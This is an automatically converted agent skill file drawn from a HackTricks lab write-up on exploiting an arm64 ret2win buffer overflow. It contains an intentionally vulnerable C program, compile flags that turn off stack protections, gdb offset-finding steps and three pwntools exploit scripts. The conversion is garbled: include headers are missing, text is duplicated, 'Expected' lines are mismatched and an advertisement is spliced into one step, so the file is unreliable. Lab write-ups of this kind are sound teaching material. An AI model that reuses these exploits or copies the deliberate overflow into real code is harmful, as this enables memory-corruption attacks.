---
id: challenge-ret2win-arm64-a7ed4f
name: Ret2win - arm64
description: This example was created using GEF: Stat gdb with gef, create pattern and use it: arm64 will try to return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).
category: pwn
triggers: [ret2win - arm64, mitigations, unknown, ret2win, arm64]
tools: [python, pwntools, gdb, objdump, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-6570f6c9dab9
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2win - arm64

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-6570f6c9dab9.json` (`TECH-95D6D0128AF1A5A4`)
**Source validation:** `imported`

## When to use

- Ret2win - arm64
- mitigations
- Unknown

## Steps

### 1. Code&#x20;

Compile without pie and canary:

```bash
#include 
#include 

void win() {
    printf("Congratulations!\n");
}

void vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 256); // <-- bof vulnerability
}

int main() {
    vulnerable_function();
    return 0;
}
```

### 2. Code&#x20; (command 2)

Compile without pie and canary:

```bash
clang -o ret2win ret2win.c -fno-stack-protector -Wno-format-security -no-pie
```

### 3. Pattern option

This example was created using GEF: Stat gdb with gef, create pattern and use it: arm64 will try to return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

```bash
gdb -q ./ret2win
pattern create 200
run
```

**Expected:** return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

### 4. Pattern option (command 2)

This example was created using GEF: Stat gdb with gef, create pattern and use it: arm64 will try to return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

```bash
pattern search $x30
```

**Expected:** return to the address in the register x30 (which was compromised), we can use that to find the pattern offset: The offset is 72 (9x48).

### 5. Stack offset option

Start by getting the stack address where the pc register is stored: Now set a breakpoint after the read() and continue until the read() is executed and set a pattern such as 13371337: Find where this pattern is stored in memory: Then: 0xfffffffff148 - 0xfffffffff100 = 0x48 = 72

```bash
gdb -q ./ret2win
b *vulnerable_function + 0xc
run
info frame
```

**Expected:** b *vulnerable_function+28 c

### 6. Regular

Get the address of the win function: Exploit:

```bash
objdump -d ret2win | grep win
ret2win:     file format elf64-littleaarch64
00000000004006c4 :
```

### 7. Regular (command 2)

Get the address of the win function: Exploit:

```python
from pwn import *

# Configuration
binary_name = './ret2win'
p = process(binary_name)

# Prepare the payload
offset = 72
ret2win_addr = p64(0x00000000004006c4)
payload = b'A' * offset + ret2win_addr

# Send the payload
p.send(payload)

# Check response
print(p.recvline())
p.close()
```

### 8. Off-by-1

Actually this is going to by more like a off-by-2 in the stored PC in the stack. Instead of overwriting all the return address we are going to overwrite only the last 2 bytes with 0x06c4. You can find another off-by-one example in ARM64 in https://8ksec.io/arm64-reversing-and-exploitation-part-9-exploiting-an-off-by-one-overflow-vulnerability/, which is a real off-by-one in a fictitious vulnerability.

```python
from pwn import *

# Configuration
binary_name = './ret2win'
p = process(binary_name)

# Prepare the payload
offset = 72
ret2win_addr = p16(0x06c4)
payload = b'A' * offset + ret2win_addr

# Send the payload
p.send(payload)

# Check response
print(p.recvline())
p.close()
```

**Expected:** return address we are going to overwrite only the last 2 bytes with 0x06c4.

### 9. Off-by-2

Without a leak we don't know the exact address of the winning function but we can know the offset of the function from the binary and knowing that the return address we are overwriting is already pointing to a close address, it's possible to leak the offset to the win function (0x7d4) in this case and just use that offset: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or

```python
from pwn import *

# Configuration
binary_name = './ret2win'
p = process(binary_name)

# Prepare the payload
offset = 72
ret2win_addr = p16(0x07d4)
payload = b'A' * offset + ret2win_addr

# Send the payload
p.send(payload)

# Check response
print(p.recvline())
p.close()
```

## Placeholders to review

`STDIN_FILENO`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
